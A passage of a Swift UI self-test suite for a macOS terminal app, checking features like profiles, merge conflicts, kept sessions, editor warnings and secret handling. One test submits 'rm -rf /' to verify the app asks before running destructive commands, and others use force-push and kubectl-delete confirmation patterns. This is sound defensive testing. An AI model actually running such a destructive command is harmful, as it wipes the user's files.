            var ok = await wait(5) { !pane.backgroundImageView.isHidden && pane.backgroundImageView.layer?.contents != nil }
            check("a background picture shows behind the terminal", ok && pane.backgroundImageView.layer?.contentsGravity == .resizeAspect
                    && GhosttyRuntime.shared.configText.contains("background-opacity = 0.6") && wc.window?.isOpaque == true,
                  "hidden=\(pane.backgroundImageView.isHidden) gravity=\(pane.backgroundImageView.layer?.contentsGravity.rawValue ?? "-") opaque=\(wc.window?.isOpaque ?? false)")
            check("the picture covers the input line but not the status row",
                  pane.backgroundImageView.frame.minY == pane.footer.frame.maxY && pane.backgroundImageView.frame.maxY == pane.bounds.maxY)
            try? #"{"appearance":{"backgroundOpacity":0.6}}"#.write(to: AnserConfig.fileURL, atomically: true, encoding: .utf8)
            ok = await wait(5) { pane.backgroundImageView.isHidden && wc.window?.isOpaque == false }
            check("see-through without a picture shows what's behind the window", ok && (wc.window?.backgroundColor.alphaComponent ?? 1) < 0.7,
                  "alpha=\(wc.window?.backgroundColor.alphaComponent ?? 1)")
            if let saved { try? saved.write(to: AnserConfig.fileURL, atomically: true, encoding: .utf8) } else { try? FileManager.default.removeItem(at: AnserConfig.fileURL) }
            _ = await wait(5) { wc.window?.isOpaque == true }
            try? FileManager.default.removeItem(atPath: png)
        }

        // Errors stay visible: a missing command's message isn't hidden or covered by the input area.
        pane.run("anser-no-such-tool --flag # anser-selftest")
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("anser-no-such-tool") == true }
        await sleep(0.5)
        pane.layoutSubtreeIfNeeded()
        let errText = pane.surfaceView.viewportText() ?? ""
        let errLines = errText.split(separator: "\n", omittingEmptySubsequences: false).map(String.init)
        let errRow = errLines.lastIndex { $0.contains("command not found") }
        check("a missing command's error is printed", errRow != nil, errLines.suffix(4).joined(separator: " ⏎ "))
        if errRow != nil, let outputBottom = pane.outputBottomForTest {
            // Floating under the output: its top is below the last output line. At the bottom: the terminal ends above it.
            // On one page the terminal runs behind the input: what counts is that the input's text starts below the output.
            let clear = pane.followTop != nil || pane.documentMode ? pane.inputTextTopForTest <= outputBottom + 1 : pane.surfaceView.frame.minY >= pane.barTopForTest - 0.5
            check("the input area doesn't cover the error", clear,
                  "bar top \(Int(pane.barTopForTest)) · text top \(Int(pane.inputTextTopForTest)) · output bottom \(Int(outputBottom)) · terminal bottom \(Int(pane.surfaceView.frame.minY))")
        }
        snap(pane, "error-visible", full: true)

        pane.run("ls /anser-no-such-dir # anser-selftest")
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("ls /anser-no-such-dir") == true }
        await sleep(0.4)
        check("a program's error output shows too", (pane.surfaceView.viewportText() ?? "").contains("No such file or directory"))

        check("result marks never cover command text",
              !BlocksOverlayView.markFits(command: String(repeating: "x", count: 300), cellWidth: 8, markStart: 900)
                && BlocksOverlayView.markFits(command: "ls", cellWidth: 8, markStart: 900)
                && !BlocksOverlayView.markFits(command: "echo a\necho b", cellWidth: 8, markStart: 900))
        // A theme's right-side prompt on the same row keeps the time and result marks off it.
        check("marks stay off text on the right of a row",
              BlocksOverlayView.textFits("❯ ls   ", cellWidth: 8, padding: 10, markStart: 900)
                && !BlocksOverlayView.textFits("╰─(22:36:19)──> false" + String(repeating: " ", count: 80) + "(Fri,Nov20)─╯", cellWidth: 8, padding: 10, markStart: 900))

        // ---- Output search ----
        pane.run("echo anser-needle-$((40+2))-found # anser-selftest")
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-needle") == true }
        ok = await wait(5) { !Services.shared.history.searchOutput("anser-needle-42-found").isEmpty }
        check("command output is saved and searchable", ok || !Services.shared.config.saveOutput,
              Services.shared.history.searchOutput("anser-needle-42").first?.line ?? "no hit")
        wc.showHistorySearch(for: pane, scope: .output)
        ok = await wait(3) { openPickerTitles().contains { $0.contains("anser-needle") } }
        check("History → Output scope finds it", ok || !Services.shared.config.saveOutput, openPickerTitles().prefix(3).joined(separator: " | "))
        closePickers()

        // ---- Profiles: badge, tab color, ask before running ----
        Services.shared.setProfilesForTest([Profile(folder: tmp, tabColor: "red", badge: "TESTPROD", confirm: ["*danger*"])])
        pane.updateProfile()
        check("folder profile shows a badge and colors the tab",
              pane.profile?.badge == "TESTPROD" && wc.tab(for: pane)?.profileColor == "red", "\(String(describing: pane.profile))")
        pane.layoutSubtreeIfNeeded()
        snap(pane, "profile-badge")
        pane.submitFromEditor("echo danger-zone")
        ok = await wait(2) { pane.lastConfirmation != nil }
        if let alert = pane.lastConfirmation, let w = pane.window, let sheet = w.attachedSheet {
            check("profile asks before running matching commands", alert.messageText.contains("TESTPROD"), alert.messageText)
            w.endSheet(sheet, returnCode: .alertSecondButtonReturn)
            ok = await wait(2) { pane.editor.string == "echo danger-zone" }
            check("cancelling puts the command back in the editor", ok, pane.editor.string)
        } else {
            check("profile asks before running matching commands", false, "no confirmation shown")
        }
        pane.editor.clear()
        Services.shared.setProfilesForTest([])
        pane.updateProfile()
        check("profile clears when it no longer applies", pane.profile == nil && wc.tab(for: pane)?.profileColor == nil)

        // ---- Type in all panes ----
        wc.split(pane, vertical: true)
        let mate = wc.allPanes.first { $0 !== pane }!
        ok = await wait(30) { mate.session.integrated && mate.session.atPrompt }
        wc.toggleBroadcast(for: pane)
        check("broadcast turns on for the tab", wc.isBroadcasting(pane) && wc.isBroadcasting(mate))
        pane.layoutSubtreeIfNeeded()
        snap(pane, "broadcast")
        pane.submitFromEditor("echo anser-broadcast-ok # anser-selftest")
        ok = await wait(10) { mate.session.blocks.last?.command == "echo anser-broadcast-ok # anser-selftest" && mate.session.atPrompt && s.atPrompt }
        check("a command runs in every pane of the tab", ok, mate.session.blocks.last?.command ?? "none")
        wc.toggleBroadcast(for: pane)
        check("broadcast turns off", !wc.isBroadcasting(pane))
        Services.shared.tipsForcedOn = true
        Services.shared.resetTipsForTest()
        wc.close(mate)

        // ---- One-time tips ----
        for _ in 0..<6 { Services.shared.tip(in: pane) { $0.historyArrow() } }
        check("a tip appears at the moment it helps, in the status row", pane.lastTip?.contains("⌘R") == true && pane.hintText.contains("⌘R"),
              pane.hintText)
        pane.layoutSubtreeIfNeeded()
        snap(pane, "tip", full: true)
        let firstTip = pane.lastTip
        pane.hideTip()
        for _ in 0..<6 { Services.shared.tip(in: pane) { $0.historyArrow() } }
        check("each tip shows only once", pane.lastTip == firstTip)
        pane.hideTip()
        Services.shared.tipsForcedOn = false

        // ---- Notebook: workflows listed, values asked before running ----
        wc.toggleNotebookPanel()
        await sleep(0.3)
        check("notebook panel lists this project's workflows too", wc.notebookPanel.workflowCount >= 1 && wc.notebookPanel.rowTitles.contains { $0.hasPrefix("Greet and count") },
              wc.notebookPanel.rowTitles.joined(separator: ", "))
        wc.toggleNotebookPanel()
        wc.runNotebookEntry(Notebook.Entry(title: "Greet", command: "echo hi {{who}}"), in: pane)
        ok = await wait(2) { pane.window?.attachedSheet != nil }
        check("running a saved command with {{values}} asks for them first", ok)
        if let w = pane.window, let sheet = w.attachedSheet { w.endSheet(sheet, returnCode: .alertSecondButtonReturn) }
        await sleep(0.2)

        // ---- Merge conflicts ----
        let repo = tmp + "/conflict-repo"
        try? FileManager.default.removeItem(atPath: repo)
        try? FileManager.default.createDirectory(atPath: repo, withIntermediateDirectories: true)
        let g = "git -c user.email=t@t -c user.name=t"
        _ = await ScriptRunner.shared.run("""
            git init -q -b main && echo base > f.txt && git add f.txt && \(g) commit -qm base && git switch -qc other && echo theirs > f.txt && \(g) commit -qam theirs \
            && git switch -q main && echo mine > f.txt && \(g) commit -qam mine && (\(g) merge -q other >/dev/null 2>&1 || true)
            """, cwd: repo, env: s.env, timeout: 10)
        pane.run("cd \(ShellLexer.escape(repo))")
        ok = await wait(10) { s.atPrompt && s.cwd.hasSuffix("conflict-repo") }
        ok = await wait(6) { pane.conflicts.count == 1 && pane.gitOperation == .merge }
        check("conflicts show in the status row during a merge", ok, "\(pane.conflicts.map(\.path)) \(String(describing: pane.gitOperation))")
        pane.layoutSubtreeIfNeeded()
        snap(pane, "conflicts")
        wc.showConflicts(for: pane)
        ok = await wait(4) { openPickerTitles().contains("f.txt") && openPickerTitles().contains { $0.hasPrefix("Abort the merge") } }
        check("conflict resolver lists files and abort", ok, openPickerTitles().joined(separator: " | "))
        if let p = openPicker() { _ = await wait(3) { p.previewString.contains("<<<<<<<") || p.previewString.contains("mine") }; snapView(p.contentView!, "picker-conflicts") }
        closePickers()
        pane.run("git merge --abort; cd \(ShellLexer.escape(tmp))")
        _ = await wait(10) { s.atPrompt && s.cwd.hasSuffix("anser-selftest") }

        // ---- Quick terminal ----
        QuickTerminal.shared.configure("ctrl+alt+shift+f12")
        check("quick terminal shortcut registers", QuickTerminal.shared.hotKey != nil, QuickTerminal.shared.problem ?? "")
        QuickTerminal.shared.show()
        ok = await wait(3) { QuickTerminal.shared.isShown }
        let qw = QuickTerminal.shared.controller?.window
        let top = qw.map { abs($0.frame.maxY - ($0.screen ?? NSScreen.main!).visibleFrame.maxY) < 2 } ?? false
        check("quick terminal drops down at the top of the screen", ok && top && qw?.level == .floating, "\(qw?.frame ?? .zero)")
        QuickTerminal.shared.hide()
        check("quick terminal hides again", !QuickTerminal.shared.isShown)
        QuickTerminal.shared.controller?.forceClose()
        QuickTerminal.shared.configure(nil)
        wc.window?.makeKeyAndOrderFront(nil)

        // ---- Notification click returns to the tab; import from other terminals ----
        check("a finished-command notification can bring its tab back", AppDelegate.shared.reveal(sessionID: s.id))
        let themesDir = tmp + "/themes"
        try? FileManager.default.removeItem(atPath: themesDir)
        var found = Importers.Found(source: "Warp")
        found.themes = [Importers.Theme(name: "Warp - Test", text: "background = #101010\nforeground = #eeeeee\n")]
        found.entries = [Notebook.Entry(title: "Imported one", command: "echo imported-from-warp")]
        let summary = AppDelegate.performImport([found], applyLook: false, themesDir: themesDir, notebookURL: NotebookWindow.fileURL)
        let nbAfter = (try? Notebook.load(from: NotebookWindow.fileURL)) ?? Notebook()
        check("import writes themes and workflows", FileManager.default.fileExists(atPath: themesDir + "/Warp - Test")
              && nbAfter.groups.contains { $0.name == "From Warp" && $0.entries.contains { $0.command == "echo imported-from-warp" } },
              summary.replacingOccurrences(of: "\n", with: " "))

        // ---- Kept shells come back after a restart ----
        if SessionHost.shared.enabled {
            wc.addTab(cwd: tmp)
            let kp = wc.focusedPane!
            ok = await wait(30) { kp.session.integrated && kp.session.atPrompt }
            kp.run("export ANSER_KEPT=kept-42; echo before-restart-marker # anser-selftest")
            ok = await wait(10) { kp.session.atPrompt && kp.session.blocks.last?.command.contains("before-restart") == true }
            let keptID = kp.session.id
            check("new panes run through the session helper", ok && kp.session.persistent && SessionHost.shared.liveIDs().contains(keptID), keptID)
            // "Quit": save it and let go of the pane without ending the shell.
            SessionHost.shared.save(kp.session)
            kp.keepShellOnClose = true
            wc.closeTab(wc.tabs.count - 1)
            await sleep(1)
            check("the shell keeps running after its pane is gone", SessionHost.shared.liveIDs().contains(keptID))
            // "Reopen": restore the tab from its saved layout.
            SessionHost.shared.refreshLive()
            wc.addTab(restoring: .pane(cwd: tmp, session: keptID))
            let back = wc.focusedPane!
            check("it comes back as it was (ready at the prompt, same history)",
                  back.session.id == keptID && back.session.integrated && back.session.atPrompt
                    && back.session.blocks.last?.command.contains("before-restart") == true)
            ok = await wait(5) { (back.surfaceView.viewportText() ?? "").contains("before-restart-marker") }
            check("its earlier output is shown again", ok)
            back.run("echo value=$ANSER_KEPT # anser-selftest")
            ok = await wait(10) { (back.surfaceView.viewportText() ?? "").contains("value=kept-42") }
            check("it's the same shell (its variables are still set)", ok)
            snap(back, "reattached", full: true)
            wc.closeTab(wc.tabs.count - 1)
            ok = await wait(6) { !SessionHost.shared.liveIDs().contains(keptID) }
            check("closing a tab ends its shell", ok)
            wc.window?.makeKeyAndOrderFront(nil)
        } else {
            check("new panes run through the session helper", false, "helper missing or setting off")
        }

        // ---- Quick Look on hover, SSH hosts ----
        try? "hello from a previewed file\n".write(toFile: tmp + "/preview-me.txt", atomically: true, encoding: .utf8)
        let candidate = pane.previewCandidate("preview-me.txt:3")
        check("a printed file path (with :line) is found for Quick Look", candidate?.hasSuffix("preview-me.txt") == true, candidate ?? "none")
        check("missing files aren't previewed", pane.previewCandidate("no-such-file.txt") == nil)
        if let candidate {
            wc.window?.makeKeyAndOrderFront(nil)
            pane.showPreview(of: candidate, at: NSPoint(x: 80, y: 120))
            ok = await wait(2) { pane.previewShowing }
            check("hovering a path shows its preview", ok && pane.previewedPath == candidate)
            pane.mouseMovedOverOutput(at: NSPoint(x: 400, y: 400))
            check("moving away closes it", !pane.previewShowing)
        }
        let sshText = "Host prod-web *.internal\n  HostName 10.0.0.5\n  User deploy\nHost *\n  ServerAliveInterval 30\n"
        let parsedHosts = SSHConfig.hosts(in: sshText)
        check("SSH hosts come from ~/.ssh/config (patterns skipped)", parsedHosts.map(\.alias) == ["prod-web"] && parsedHosts.first?.detail == "deploy@10.0.0.5")
        Services.shared.setProfilesForTest([Profile(host: "prod-*", tabColor: "red", badge: "PRODSSH")])
        pane.sessionDidStartCommand(s, command: "ssh prod-web")
        check("a profile applies as soon as you ssh to a matching host", pane.profile?.badge == "PRODSSH", pane.sshTarget ?? "no target")
        Services.shared.setProfilesForTest([])
        pane.sessionDidShowPrompt(s)
        check("it clears when the ssh command ends", pane.profile == nil && pane.sshTarget == nil)

        // ---- Editor: mistakes, brackets, cursors, lines, ⌃R, AI, vim ----
        let edt = pane.editor
        wc.window?.makeFirstResponder(edt)
        edt.setCommand("tre -L 2 ")
        check("an unknown command is flagged once you move past it", edt.hintIssue?.message.contains("“tre”") == true, edt.hintIssue?.message ?? "none")
        edt.setCommand("echo 'oops")
        edt.setSelectedRange(NSRange(location: 0, length: 0))
        check("an unclosed quote is flagged", edt.hintIssue?.message.contains("quote") == true, edt.hintIssue?.message ?? "none")
        edt.setCommand("git push --force origin main")
        check("force push gets a warning", edt.hintIssue?.severity == .warning && edt.hintIssue?.message.contains("force-with-lease") == true)
        pane.layoutSubtreeIfNeeded()
        snap(pane, "editor-warning")
        edt.setCommand("echo $(date)")
        check("the matching bracket is highlighted", edt.bracketPair?.0 == 6 && edt.bracketPair?.1 == 11, "\(String(describing: edt.bracketPair))")
        edt.clear()
        pane.submitFromEditor("rm -rf / # anser-selftest")
        ok = await wait(2) { pane.lastConfirmation?.messageText == "Run this anyway?" }
        check("a destructive command asks before running", ok)
        if let w = pane.window, let sheet = w.attachedSheet { w.endSheet(sheet, returnCode: .alertFirstButtonReturn) }
        ok = await wait(2) { edt.string == "rm -rf / # anser-selftest" }
        check("cancelling keeps it in the editor, not run", ok && !(s.blocks.last?.command.hasPrefix("rm -rf /") ?? false))
        edt.setCommand("echo a; echo b")
        edt.setSelectedRange(NSRange(location: 5, length: 0))
        edt.extraSelections = [NSRange(location: 13, length: 0)]
        edt.insertText("X", replacementRange: NSRange(location: NSNotFound, length: 0))
        check("typing goes to every cursor", edt.string == "echo Xa; echo Xb", edt.string)
        edt.deleteBackward(nil)
        check("backspace too", edt.string == "echo a; echo b", edt.string)
        edt.setCommand("ls foo; cat foo")
        edt.setSelectedRange(NSRange(location: 3, length: 3))
        edt.selectNextOccurrence()
        edt.insertText("bar", replacementRange: NSRange(location: NSNotFound, length: 0))
        check("⌥⌘G adds the next match", edt.string == "ls bar; cat bar", edt.string)
        edt.setCommand("echo one\necho two")
        edt.setSelectedRange(NSRange(location: 0, length: 0))
        edt.toggleComment()
        let commented = edt.string
        edt.toggleComment()
        check("⌘/ comments a line out and back", commented == "# echo one\necho two" && edt.string == "echo one\necho two", commented)
        edt.setSelectedRange(NSRange(location: 0, length: 0))
        edt.moveLines(up: false)
        check("⌃⌘↓ moves a line down", edt.string == "echo two\necho one", edt.string)
        edt.duplicateLines(up: false)
        check("⇧⌥↓ duplicates it", edt.string.components(separatedBy: "\n").count == 3)
        edt.setCommand("anser-needle")
        edt.startInlineHistory()
        ok = await wait(2) { edt.popup.isVisible && edt.popup.items.contains { $0.insert.contains("anser-needle") } }
        check("⌃R shows matching history right under the editor", ok)
        snap(pane, "inline-history", full: true)
        edt.hidePopup()
        let hadAI = Services.shared.aiForcedOn, oldAI = Services.shared.aiOverride
        Services.shared.aiForcedOn = true
        Services.shared.ai = AIHelp(apiKey: { "k" }, transport: { _ in
            (200, Data(try! JSONSerialization.data(withJSONObject: ["stop_reason": "end_turn",
                "content": [["type": "text", "text": "Sizes, biggest last:\n```sh\ndu -sh * | sort -h\n```"]]])))
        })
        // A real event goes through the app first, like a key press would: macOS closes
        // its automatic undo group only after events (the test's edits above had none).
        if let e = NSEvent.otherEvent(with: .applicationDefined, location: .zero, modifierFlags: [], timestamp: 0,
                                      windowNumber: 0, context: nil, subtype: 0, data1: 0, data2: 0) { NSApp.postEvent(e, atStart: false) }
        await sleep(0.1)
        edt.setCommand("# biggest folders here")
        await sleep(0.05)
        check("a # line offers AI on Tab", edt.isAIRequest && pane.hintText.contains("Tab asks"), pane.hintText)
        edt.askAIInline()
        ok = await wait(5) { edt.string == "du -sh * | sort -h" }
        check("# description + Tab becomes the command", ok, edt.string)
        snap(pane, "ai-inline")
        await sleep(0.1)
        let um = edt.undoManager
        let diag = "level \(um?.groupingLevel ?? -1) · canUndo \(um?.canUndo ?? false) · same manager as window: \(um === wc.window?.undoManager)"
        edt.breakUndoCoalescing()
        edt.undoManager?.undo()     // what ⌘Z does in the editor (sent straight to it: other test windows may be in front)
        let afterOne = edt.string
        check("⌘Z brings your words back", afterOne == "# biggest folders here", "after ⌘Z: '\(afterOne)' · \(diag) · first responder is editor: \(wc.window?.firstResponder === edt)")
        Services.shared.aiForcedOn = hadAI
        Services.shared.aiOverride = oldAI
        Services.shared.setVimForTest(true)
        func key(_ c: String, _ code: UInt16 = 0) {
            if let e = NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [], timestamp: 0, windowNumber: wc.window?.windowNumber ?? 0,
                                        context: nil, characters: c, charactersIgnoringModifiers: c, isARepeat: false, keyCode: code) { edt.keyDown(with: e) }
        }
        edt.setCommand("echo hello world")
        await sleep(0.05)   // real key presses each arrive in their own event (and undo step)
        key("\u{1b}", 53)
        check("Esc enters vim normal mode", edt.vimNormal && pane.hintText.contains("NORMAL"))
        snap(pane, "vim-normal")
        key("0"); key("w")
        await sleep(0.05)
        check("0 and w move like vim", edt.selectedRange().location == 5, "\(edt.selectedRange().location)")
        key("d"); key("w")
        await sleep(0.05)
        check("dw deletes a word", edt.string == "echo world", edt.string)
        key("u")
        check("u undoes", edt.string == "echo hello world", edt.string)
        key("A")
        check("A appends (back to typing)", !edt.vimNormal && edt.selectedRange().location == (edt.string as NSString).length)
        Services.shared.setVimForTest(false)
        edt.clear()

        // ---- Timing, blame, find in all tabs, pictures, sharing, VoiceOver ----
        let hist = Services.shared.history
        let timed = "sleep 2 # anser-selftest-timing"
        for d in [4.0, 4.0] { let id = hist.recordStart(command: timed, cwd: tmp, session: nil); hist.recordFinish(id: id, exitCode: 0, duration: d) }
        check("history knows how long a command usually takes", PaneView.usefulTiming(for: timed)?.typical == 4)
        pane.run(timed)
        ok = await wait(3) { pane.runningLabelText.contains("usually 4.0s") }
        check("a running command shows its usual time", ok, pane.runningLabelText)
        snap(pane, "timing")
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command == timed }

        // A clean repository (the main test folder is set up as an unsafe one on purpose).
        let blameRepo = tmp + "/blame-repo"
        try? FileManager.default.removeItem(atPath: blameRepo)
        try? FileManager.default.createDirectory(atPath: blameRepo, withIntermediateDirectories: true)
        _ = await ScriptRunner.shared.run("git init -q && printf 'first line\\nsecond line\\n' > blame-me.txt && git add blame-me.txt && git -c user.email=t@t -c user.name=Tester commit -qm 'add blame file'",
                                          cwd: blameRepo, env: s.env, timeout: 5)
        wc.showBlame(for: pane, path: blameRepo + "/blame-me.txt", line: 2)
        ok = await wait(5) { openPicker()?.itemTitles.contains { $0.contains("second line") } == true && openPicker()?.selectedRowIndex == 1 }
        check("blame opens at the line you asked about", ok, openPickerTitles().joined(separator: " | "))
        if let p = openPicker() {
            _ = await wait(3) { p.previewString.contains("add blame file") }
            check("blame shows who changed it and the commit", p.previewString.contains("add blame file") && (p.itemTitles.first.map { _ in true } ?? false))
            snapView(p.contentView!, "picker-blame")
        }
        closePickers()

        pane.run("echo anser-alltabs-$((7*6)) # anser-selftest")
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("alltabs") == true }
        await sleep(0.5)
        let homeTab = wc.selectedIndex
        wc.addTab(cwd: tmp)
        let otherPane = wc.focusedPane!
        _ = await wait(20) { otherPane.session.integrated && otherPane.session.atPrompt }
        wc.showSearchAllTabs(for: otherPane)
        ok = await wait(3) { openPicker() != nil }
        if let p = openPicker() {
            p.setQuery("alltabs-42")
            ok = await wait(3) { p.refresh(); return p.itemTitles.contains { $0.contains("anser-alltabs-42") } }
            check("Search → All tabs finds output from another tab", ok, p.itemTitles.prefix(3).joined(separator: " | "))
            p.acceptSelectedForTest()
            ok = await wait(2) { wc.selectedIndex == homeTab }
            check("choosing a result goes to its tab", ok)
        }
        closePickers()
        wc.closeTab(wc.tabs.count - 1)
        wc.selectTab(homeTab)

        pane.run(#"printf '\033_Gi=31,s=1,v=1,a=q,t=d,f=24;AAAA\033\\'; read -rs -t 2 -d '\' r; [[ $r == *OK* ]] && echo kitty-graphics-ok # anser-selftest"#)
        ok = await wait(8) { (pane.surfaceView.viewportText() ?? "").contains("kitty-graphics-ok") }
        check("the terminal shows pictures (kitty graphics)", ok)
        pane.run("whence -w imgcat # anser-selftest")
        ok = await wait(5) { (pane.surfaceView.viewportText() ?? "").contains("imgcat: ") }
        check("imgcat is available", ok && !(pane.surfaceView.viewportText() ?? "").contains("imgcat: none"))

        var share: TabShare?
        TabShare.start(for: pane) { share = $0 }
        ok = await wait(3) { share != nil }
        check("sharing a tab starts a read-only page", ok, share?.link ?? "no share")
        if let share {
            let page = try? await URLSession.shared.data(from: URL(string: share.localLink)!)
            let html = page.map { String(decoding: $0.0, as: UTF8.self) } ?? ""
            let bad = try? await URLSession.shared.data(from: URL(string: "http://127.0.0.1:\(share.port)/s/not-the-secret")!)
            check("the page needs the secret link", html.contains("read-only") && (bad?.1 as? HTTPURLResponse)?.statusCode == 404)
            pane.run("echo anser-share-$((6*7)) # anser-selftest")
            _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("anser-share") == true }
            let seen = SentBodies()
            let reader = Task {
                if let (bytes, _) = try? await URLSession.shared.bytes(from: URL(string: share.localLink + "/events")!) {
                    for try await line in bytes.lines where line.contains("anser-share-42") { seen.add(line); break }
                }
            }
            ok = await wait(6) { !seen.all.isEmpty }
            check("viewers see the tab's screen live", ok)
            pane.layoutSubtreeIfNeeded()
            snap(pane, "sharing")
            reader.cancel()
            share.stop()
            check("sharing stops", TabShare.share(for: pane) == nil)
        }

        // ---- Live tools: waiting, servers, cloud context, filter, tasks, secrets, reconnect, compare, data ----
        let live = NSTemporaryDirectory() + "anser-st-live"
        try? FileManager.default.removeItem(atPath: live)
        try? FileManager.default.createDirectory(atPath: live, withIntermediateDirectories: true)

        // Waiting for an answer.
        pane.run("read -q 'REPLY?Proceed? [y/N] ' ; echo answered # anser-selftest")
        ok = await wait(8) { pane.waitState?.kind == .confirm }
        check("a y/n prompt marks the pane as waiting", ok, pane.waitState?.line ?? "none")
        check("the tab shows it's waiting", wc.tab(for: pane).map { wc.activity(of: $0) } == .waiting)
        pane.layoutSubtreeIfNeeded()
        check("the waiting chip shows", !pane.waitChip.isHidden && pane.waitChip.text.contains("y/n"), pane.waitChip.text)
        snap(pane, "waiting")
        pane.surfaceView.sendText("n")
        ok = await wait(6) { s.atPrompt && pane.waitState == nil }
        check("answering clears the waiting state", ok)

        // Servers a tab started.
        let port = 48000 + Int.random(in: 0..<900)
        pane.run("python3 -m http.server \(port) --bind 127.0.0.1 # anser-selftest")
        ok = await wait(15) {
            ServerMonitor.shared.check()
            return ServerMonitor.shared.servers(for: pane).contains { $0.port == port }
        }
        check("a server the tab started is found", ok, ServerMonitor.shared.servers(for: pane).map { "\($0.process):\($0.port)" }.joined(separator: ","))
        pane.refreshBar()
        pane.layoutSubtreeIfNeeded()
        check("the server chip shows its port", pane.serverChip.text.contains(":\(port)"), pane.serverChip.text)
        snap(pane, "server-chip")
        if let srv = ServerMonitor.shared.servers(for: pane).first(where: { $0.port == port }) { ServerMonitor.stop(pid: srv.pid) }
        ok = await wait(8) { s.atPrompt }
        check("stopping the server ends the command", ok)
        ok = await wait(8) { ServerMonitor.shared.check(); return ServerMonitor.shared.servers(for: pane).isEmpty }
        check("the server chip goes away", ok)

        // Cloud context chip from KUBECONFIG, and a profile for a prod cluster.
        let kubeFile = live + "/kubeconfig"
        try? "contexts:\n- context:\n    cluster: c\n    namespace: payments\n  name: st-prod-eu\n- context:\n    cluster: d\n  name: st-dev\ncurrent-context: st-prod-eu\n"
            .write(toFile: kubeFile, atomically: true, encoding: .utf8)
        pane.run("export KUBECONFIG=\(ShellLexer.escape(kubeFile)) # anser-selftest")
        ok = await wait(6) { s.atPrompt && s.cloudVars.kubeconfig == kubeFile }
        check("the shell reports KUBECONFIG", ok, s.cloudVars.kubeconfig ?? "nil")
        var prodProfile = Profile(name: "prod cluster", tabColor: "red", badge: "PROD", confirm: ["*delete*"])
        prodProfile.kubeContext = "st-prod*"
        Services.shared.setProfilesForTest([prodProfile])
        pane.cloudCache = nil
        pane.editor.setCommand("kubectl get pods")
        pane.editorContentChanged()
        pane.refreshBar()
        pane.layoutSubtreeIfNeeded()
        check("the context chip shows the cluster and badge", pane.contextChip.text.contains("PROD") && pane.contextChip.text.contains("st-prod-eu/payments"), pane.contextChip.text)
        snap(pane, "context-chip")
        check("risky commands on that cluster ask first", pane.contextProfile(for: "kubectl delete pod web")?.needsConfirmation("kubectl delete pod web") == true
              && pane.contextProfile(for: "ls") == nil)
        Services.shared.setProfilesForTest([])
        pane.editor.setCommand("")
        pane.run("unset KUBECONFIG # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.cloudVars.kubeconfig == nil }
        pane.cloudCache = nil
        pane.refreshBar()

        // Filter output.
        pane.run("printf 'ok 1\\nerror: boom\\nok 2\\nwarning: hmm\\nDownloading 1/3\\nDownloading 2/3\\nDownloading 3/3\\n' # anser-selftest")
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("Downloading") == true }
        await sleep(0.4)
        pane.toggleFilterPanel()
        if let fp = pane.filterPanel {
            fp.setForTest(query: "", level: 2)
            check("filter shows errors only", fp.shown.map(\.text) == ["error: boom"], fp.shown.map(\.text).joined(separator: " | "))
            fp.setForTest(query: "", level: 0)
            check("filter folds repeated lines", fp.shown.contains { $0.count == 3 && $0.text.hasPrefix("Downloading 3/3") }, fp.shown.map { "\($0.text)×\($0.count)" }.joined(separator: " | "))
            fp.setForTest(query: "boom", level: 0)
            pane.layoutSubtreeIfNeeded()
            snap(pane, "filter")
            pane.toggleFilterPanel()
        }
        check("filter panel opens and closes", pane.filterPanel == nil)

        // Project tasks in the sidebar.
        try? #"{"scripts":{"dev":"vite","test":"vitest"}}"#.write(toFile: live + "/package.json", atomically: true, encoding: .utf8)
        try? "build: ## compile\n\techo built\n".write(toFile: live + "/Makefile", atomically: true, encoding: .utf8)
        pane.run("cd \(ShellLexer.escape(live)) # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.cwd == live }
        check("project tasks are found", ProjectTasks.find(from: s.cwd)?.tasks.map(\.name) == ["dev", "test", "build"],
              ProjectTasks.find(from: s.cwd)?.tasks.map(\.name).joined(separator: ",") ?? "none")
        wc.tabBar.clickSidebarButton()
        ok = await wait(5) { wc.sidebar.sectionTitles.contains { $0.hasPrefix("TASKS") } }
        check("the sidebar lists project tasks", ok, wc.sidebar.sectionTitles.joined(separator: ", "))
        wc.window?.contentView?.layoutSubtreeIfNeeded()
        snapView(wc.sidebar, "sidebar-tasks")
        wc.tabBar.clickSidebarButton()

        // Secrets: filled in as the command runs, never kept.
        SecretBroker.testValues = ["st-token": "s3cr3t-v4lue"]
        pane.run("echo got-{{secret:st-token}}-done # anser-selftest")
        ok = await wait(8) { s.atPrompt && (pane.surfaceView.viewportText() ?? "").contains("got-s3cr3t-v4lue-done") }
        check("a {{secret:…}} is filled in when the command runs", ok)
        let kept = Services.shared.history.entries(session: s.id, limit: 3).first?.command ?? ""
        check("history keeps {{secret:…}}, not the value", kept.contains("{{secret:st-token}}") && !kept.contains("s3cr3t"), kept)
        check("the command block keeps it too", s.blocks.last?.command.contains("{{secret:st-token}}") == true)
        SecretBroker.testValues = nil

        // Compare with the previous run.
        let cmpCmd = "[[ -f st-cmp ]] && echo second-run || echo first-run; touch st-cmp # anser-selftest"
        pane.run(cmpCmd)
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command == cmpCmd }
        await sleep(0.5)
        pane.run(cmpCmd)
        _ = await wait(6) { s.atPrompt && s.blocks.filter { $0.command == cmpCmd }.count == 2 }
        await sleep(0.6)
        if let i = s.blocks.indices.last { pane.captureOutput(forBlockAt: i) }
        await sleep(0.3)
        DiffViewer.openViewers.forEach { $0.close() }
        if let i = s.blocks.indices.last { pane.compareWithPreviousRun(block: i) }
        let dv = DiffViewer.openViewers.first
        check("compare shows what changed since the last run", dv?.lastSummary.added == 1 && dv?.lastSummary.removed == 1,
              "\(dv?.lastSummary.added ?? -1)+ \(dv?.lastSummary.removed ?? -1)-")
        if let dv, let v = dv.contentView { snapView(v, "compare") }
        DiffViewer.openViewers.forEach { $0.close() }

        // Table viewer.
        pane.run("printf 'NAME   READY   AGE\\nweb    1/1     5d\\napi    0/1     12m\\n' # anser-selftest")
